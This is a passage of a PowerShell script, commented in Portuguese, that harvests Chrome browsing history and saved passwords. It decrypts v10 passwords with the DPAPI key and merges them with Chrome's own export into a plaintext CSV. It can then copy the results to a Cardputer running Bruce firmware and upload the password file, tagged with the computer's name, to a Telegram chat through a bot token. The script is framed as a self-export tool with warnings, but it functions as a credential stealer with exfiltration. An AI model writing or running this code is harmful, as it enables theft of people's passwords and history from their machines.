    $entradasCsv = [System.Collections.Generic.List[string]]::new()
    foreach ($entrada in $SenhasCsv) {
        if (-not $entrada) { continue }
        $texto = [string]$entrada
        if (Test-Path -LiteralPath $texto -PathType Leaf) {
            $entradasCsv.Add($texto)
        } else {
            foreach ($parte in ($texto -split ',')) {
                $limpo = $parte.Trim().Trim('"').Trim("'")
                if ($limpo) { $entradasCsv.Add($limpo) }
            }
        }
    }
    foreach ($csvEntrada in $entradasCsv) {
        $csvFull = [System.IO.Path]::GetFullPath($csvEntrada)
        if (-not (Test-Path -LiteralPath $csvFull -PathType Leaf)) { throw "Arquivo -SenhasCsv não encontrado: $csvFull" }
        $itensCsv = @(Read-ChromeSenhasCsv -Caminho $csvFull)
        foreach ($it in $itensCsv) { $senhasOficiaisPre.Add($it) }
        $caminhosCsvPre.Add($csvFull)
    }
    $temCsvPre = $caminhosCsvPre.Count -gt 0
}

$timestamp = Get-Date -Format 'yyyy-MM-dd_HHmmss'
if (-not $PastaSaida) {
    $pastaDesktop = ''
    try { $pastaDesktop = [Environment]::GetFolderPath('Desktop') } catch { }
    if (-not $pastaDesktop) { $pastaDesktop = Join-Path $env:USERPROFILE 'Desktop' }
    $PastaSaida = Join-Path $pastaDesktop "export-chrome-$timestamp"
}
$PastaSaida = [System.IO.Path]::GetFullPath($PastaSaida)

New-Item -ItemType Directory -Force -Path $PastaSaida | Out-Null
Restrict-PastaAoUsuario -Pasta $PastaSaida
Write-Host "Pasta de saída: $PastaSaida"

$tempDir = Join-Path ([System.IO.Path]::GetTempPath()) ('chrome-export-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Force -Path $tempDir | Out-Null

$resumoLinhas = [System.Collections.Generic.List[string]]::new()
$csvDetectadoEmDownloads = $false
$caminhoCsvUsado = $null
$codigoSaida = 0

try {
    $perfisSelecionados = @(Get-PerfisChrome -UserDataDir $ChromeUserDataDir -Filtro $Perfis)
    Write-Host ("Perfis: " + (($perfisSelecionados | ForEach-Object { $_.Name }) -join ', '))

    # ---------------- Histórico ----------------
    $historico = [System.Collections.Generic.List[object]]::new()
    $contagemHistorico = [ordered]@{}
    foreach ($perfil in $perfisSelecionados) {
        $histPath = Join-Path $perfil.FullName 'History'
        if (-not (Test-Path -LiteralPath $histPath -PathType Leaf)) {
            Write-Warning "Sem arquivo History no perfil $($perfil.Name)."
            continue
        }
        try {
            $itensHist = @(Get-HistoricoPerfil -Perfil $perfil.Name -CaminhoHistory $histPath -TempDir $tempDir)
            foreach ($h in $itensHist) { $historico.Add($h) }
            $contagemHistorico[$perfil.Name] = $itensHist.Count
            Write-Host "Histórico [$($perfil.Name)]: $($itensHist.Count) visitas"
        } catch {
            Write-Warning "Falha ao ler o histórico do perfil $($perfil.Name): $($_.Exception.Message)"
        }
    }
    $historicoOrdenado = @($historico | Sort-Object -Property epoch -Descending)
    Export-CsvComCabecalho -Dados $historicoOrdenado -Colunas @('data_hora', 'perfil', 'titulo', 'url') -Caminho (Join-Path $PastaSaida 'historico.csv')

    # ---------------- Senhas (v10 direto) ----------------
    $chaveDpapi = $null
    try { $chaveDpapi = Get-ChaveDpapi -LocalStatePath (Join-Path $ChromeUserDataDir 'Local State') } catch { Write-Warning "Não consegui ler a chave DPAPI: $($_.Exception.Message)" }
    if ($null -eq $chaveDpapi) { Write-Warning 'Chave DPAPI indisponível: as senhas v10 não poderão ser decifradas diretamente.' }

    $senhasDiretas = [System.Collections.Generic.List[object]]::new()
    $statsSenhas = [ordered]@{}
    foreach ($perfil in $perfisSelecionados) {
        try {
            $res = Get-SenhasDiretasPerfil -Perfil $perfil.Name -PastaPerfil $perfil.FullName -TempDir $tempDir -ChaveDpapi $chaveDpapi
            foreach ($s in $res.Itens) { $senhasDiretas.Add($s) }
            $statsSenhas[$perfil.Name] = $res
            Write-Host "Senhas diretas [$($perfil.Name)]: v10=$($res.V10), v20=$($res.V20), sem senha=$($res.SemSenha), falhas=$($res.Falhas)"
        } catch {
            Write-Warning "Falha ao ler senhas do perfil $($perfil.Name): $($_.Exception.Message)"
        }
    }

    # Grava desde já o que foi decifrado diretamente (v10), em um arquivo PARCIAL separado.
    # Se a execução for interrompida ou se você abrir o parcial no Excel, o senhas.csv final
    # (escrito uma única vez no fim) não é afetado.
    $csvParcial = Join-Path $PastaSaida 'senhas_parcial.csv'
    Export-CsvComCabecalho -Dados $senhasDiretas.ToArray() -Colunas @('nome', 'url', 'usuario', 'senha', 'nota', 'origem', 'perfil') -Caminho $csvParcial

    # ---------------- Senhas (export oficial do Chrome) ----------------
    $senhasOficiais = @()
    if ($temCsvPre) {
        $senhasOficiais = $senhasOficiaisPre.ToArray()
        $caminhoCsvUsado = ($caminhosCsvPre -join '; ')
        Write-Host "CSV(s) do Chrome carregado(s): $caminhoCsvUsado ($($senhasOficiais.Count) linhas)"
    } elseif (-not $PularExportChrome) {
        $resultadoExport = Invoke-ExportacaoChrome -TimeoutSegundos $TimeoutExportSegundos -DownloadsDir (Get-DownloadsDir)
        if ($resultadoExport) {
            $senhasOficiais = @($resultadoExport.Itens)
            $caminhoCsvUsado = $resultadoExport.Arquivo
            $csvDetectadoEmDownloads = $true
        } else {
            $codigoSaida = 2
            Write-Warning 'Nenhum CSV oficial foi carregado; seguindo apenas com as senhas v10 decifráveis diretamente.'
        }
    }

    # ---------------- Consolidação ----------------
    $senhasFinal = [System.Collections.Generic.List[object]]::new()
    $vistos = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::Ordinal)
    $sep = [string][char]31
    foreach ($e in @($senhasOficiais) + @($senhasDiretas)) {
        $chave = ([string]$e.url).Trim().ToLowerInvariant() + $sep + ([string]$e.usuario).Trim().ToLowerInvariant() + $sep + [string]$e.senha
        if ($vistos.Add($chave)) { $senhasFinal.Add($e) }
    }
    Export-CsvComCabecalho -Dados $senhasFinal.ToArray() -Colunas @('nome', 'url', 'usuario', 'senha', 'nota', 'origem', 'perfil') -Caminho (Join-Path $PastaSaida 'senhas.csv')
    # O parcial já cumpriu o papel; tenta removê-lo (se estiver aberto no Excel, só avisa).
    if (Test-Path -LiteralPath $csvParcial) {
        try { Remove-Item -LiteralPath $csvParcial -Force -ErrorAction Stop }
        catch { Write-Warning "O arquivo parcial $csvParcial está aberto em outro programa e não pôde ser removido; o senhas.csv final já está completo." }
    }

    # ---------------- Resumo ----------------
    $totalOficial = @($senhasOficiais).Count
    $totalDiretas = @($senhasDiretas).Count
    $totalFinal = $senhasFinal.Count
    $totalV20 = 0
    $partesV20 = @()
    foreach ($nomePerfil in $statsSenhas.Keys) {
        $st = $statsSenhas[$nomePerfil]
        $totalV20 += [int]$st.V20
        if ([int]$st.V20 -gt 0) { $partesV20 += "$nomePerfil ($($st.V20))" }
    }
    $resumoLinhas.Add("Exportação do Chrome - $timestamp")
    $resumoLinhas.Add("Pasta de saída: $PastaSaida")
    $resumoLinhas.Add("Perfis processados: " + (($perfisSelecionados | ForEach-Object { $_.Name }) -join ', '))
    $resumoLinhas.Add('')
    $resumoLinhas.Add('HISTÓRICO (historico.csv)')
    $resumoLinhas.Add("  Total de visitas: $($historicoOrdenado.Count)")
    foreach ($k in $contagemHistorico.Keys) { $resumoLinhas.Add("  ${k}: $($contagemHistorico[$k])") }
    $resumoLinhas.Add('')
    $resumoLinhas.Add('SENHAS (senhas.csv)')
    $resumoLinhas.Add("  Total de entradas (sem duplicatas): $totalFinal (linhas lidas: CSV oficial do Chrome=$totalOficial; v10 diretas=$totalDiretas)")
    $resumoLinhas.Add("  CSV(s) oficial(is) usado(s): " + $(if ($caminhoCsvUsado) { $caminhoCsvUsado } else { '(nenhum)' }))
    foreach ($nomePerfil in $statsSenhas.Keys) {
        $st = $statsSenhas[$nomePerfil]
        $resumoLinhas.Add("  ${nomePerfil}: v10=$($st.V10), v20=$($st.V20), sem senha=$($st.SemSenha), falhas=$($st.Falhas), outros formatos=$($st.Outros)")
    }
    if ($totalV20 -gt 0) {
        $resumoLinhas.Add("  Linhas em v20 nas bases locais: $totalV20 (" + ($partesV20 -join ', ') + ").")
        $resumoLinhas.Add('  O script não decifra v20 (App-Bound Encryption); elas só entram via export oficial do Chrome no perfil correspondente.')
    }
    $resumoLinhas.Add('')
    $resumoLinhas.Add('AVISOS')
    $resumoLinhas.Add('  - senhas.csv contém senhas em texto puro. Guarde com cuidado, não envie para terceiros e apague depois de usar.')
    if ($csvDetectadoEmDownloads -and $caminhoCsvUsado) {
        if ($ApagarCsvExportado) {
            try {
                Remove-Item -LiteralPath $caminhoCsvUsado -Force -ErrorAction Stop
                $resumoLinhas.Add("  - O CSV original exportado pelo Chrome foi apagado de Downloads: $caminhoCsvUsado")
            } catch {
                $resumoLinhas.Add("  - Não foi possível apagar o CSV original em Downloads: $caminhoCsvUsado ($($_.Exception.Message))")
            }
        } else {
            $resumoLinhas.Add("  - O Chrome deixou uma cópia em texto puro em: $caminhoCsvUsado (apague após conferir, ou use -ApagarCsvExportado).")
        }
    }
    [System.IO.File]::WriteAllLines((Join-Path $PastaSaida 'resumo.txt'), $resumoLinhas, [System.Text.UTF8Encoding]::new($true))

    Write-Host ''
    Write-Host 'Concluído.' -ForegroundColor Green
    Write-Host "  historico.csv : $($historicoOrdenado.Count) visitas"
    Write-Host "  senhas.csv    : $totalFinal senhas (linhas lidas: CSV oficial=$totalOficial, v10 diretas=$totalDiretas; duplicatas removidas)"
    if ($totalV20 -gt 0 -and $totalOficial -eq 0) {
        Write-Warning "Ainda faltam $totalV20 linhas v20 que só o Chrome decifra: $($partesV20 -join ', '). Rode de novo sem -PularExportChrome e exporte pelo Chrome (ou passe -SenhasCsv)."
    } elseif ($totalV20 -gt 0) {
        Write-Host "  v20 nas bases locais: $totalV20 ($($partesV20 -join ', ')) - entram conforme os CSVs oficiais carregados (cada export cobre um perfil)." -ForegroundColor DarkYellow
    }
    if ($csvDetectadoEmDownloads -and $caminhoCsvUsado -and -not $ApagarCsvExportado) {
        Write-Warning "O Chrome deixou o CSV original em texto puro em: $caminhoCsvUsado - apague depois de conferir."
    }
    Write-Warning "senhas.csv está em texto puro. Pasta restrita ao seu usuário: $PastaSaida"

    # -----------------------------------------------------------------------
    # Cardputer (opcional): aguarda o SD aparecer como Mass Storage via USB
    # (Bruce: Files > Mass Storage; dispositivo USB ESP32 BRUCE) e copia a pasta.
    # -----------------------------------------------------------------------
    if ($EnviarParaCardputer) {
        Write-Host ''
        Write-Host 'Cardputer: no aparelho, abra Files > Mass Storage (Bruce) para o SD aparecer como unidade USB.' -ForegroundColor Cyan
        Write-Host "Aguardando a unidade do Cardputer por até $TimeoutCardputerSegundos s..." -ForegroundColor Cyan
        $prazoCard = (Get-Date).AddSeconds([Math]::Max(0, $TimeoutCardputerSegundos))
        $unidadeCard = $null
        while ($true) {
            $unidadeCard = Get-UnidadeCardputer -Forcar $CardputerUnidade
            if ($unidadeCard) { break }
            if ((Get-Date) -ge $prazoCard) { break }
            Start-Sleep -Milliseconds 1000
        }
        if ($unidadeCard) {
            try {
                $destinoCard = Copy-ExportParaCardputer -PastaSaida $PastaSaida -RaizCardputer $unidadeCard.Raiz -Timestamp $timestamp
                $qtdCard = @(Get-ChildItem -LiteralPath $destinoCard -File -ErrorAction SilentlyContinue).Count
                Write-Host "Cardputer: arquivos copiados para $destinoCard ($qtdCard arquivos, SHA256 conferido)" -ForegroundColor Green
            } catch {
                Write-Warning "Cardputer: falha ao copiar: $($_.Exception.Message)"
            }
        } else {
            Write-Warning "Cardputer: unidade Mass Storage do Bruce (USB ESP32 BRUCE) não apareceu em $TimeoutCardputerSegundos s. Os arquivos continuam em $PastaSaida. Use -CardputerUnidade E: se necessário."
        }
    }

    # -----------------------------------------------------------------------
    # Telegram (opcional): envia os arquivos gerados via sendDocument
    # A config (lida e apagada no inicio) fica apenas em memoria.
    # -----------------------------------------------------------------------
    if ($telegramToken -and $telegramChatId) {
        $arquivosTelegram = @(
            (Join-Path $PastaSaida 'historico.csv'),
            (Join-Path $PastaSaida 'senhas.csv'),
            (Join-Path $PastaSaida 'resumo.txt')
        )
        $legendaTelegram = "$env:COMPUTERNAME - export-chrome $timestamp"
        try {
            $telegramStatus = Send-TelegramArquivos -Token $telegramToken -ChatId $telegramChatId -Arquivos $arquivosTelegram -LegendaPrefixo $legendaTelegram
        } catch {
            $mensagem = [string]$_.Exception.Message
            if ($telegramToken) { $mensagem = $mensagem.Replace($telegramToken, '***') }
            $telegramStatus = "falha no envio: $mensagem"
        }
    }
    Write-Host "Telegram: $telegramStatus"
} finally {
    if ($tempDir -and (Test-Path -LiteralPath $tempDir)) {
        try { Remove-Item -LiteralPath $tempDir -Recurse -Force -ErrorAction Stop }
        catch { Write-Warning "Não consegui apagar a pasta temporária $tempDir : $($_.Exception.Message)" }
    }
}
exit $codigoSaida
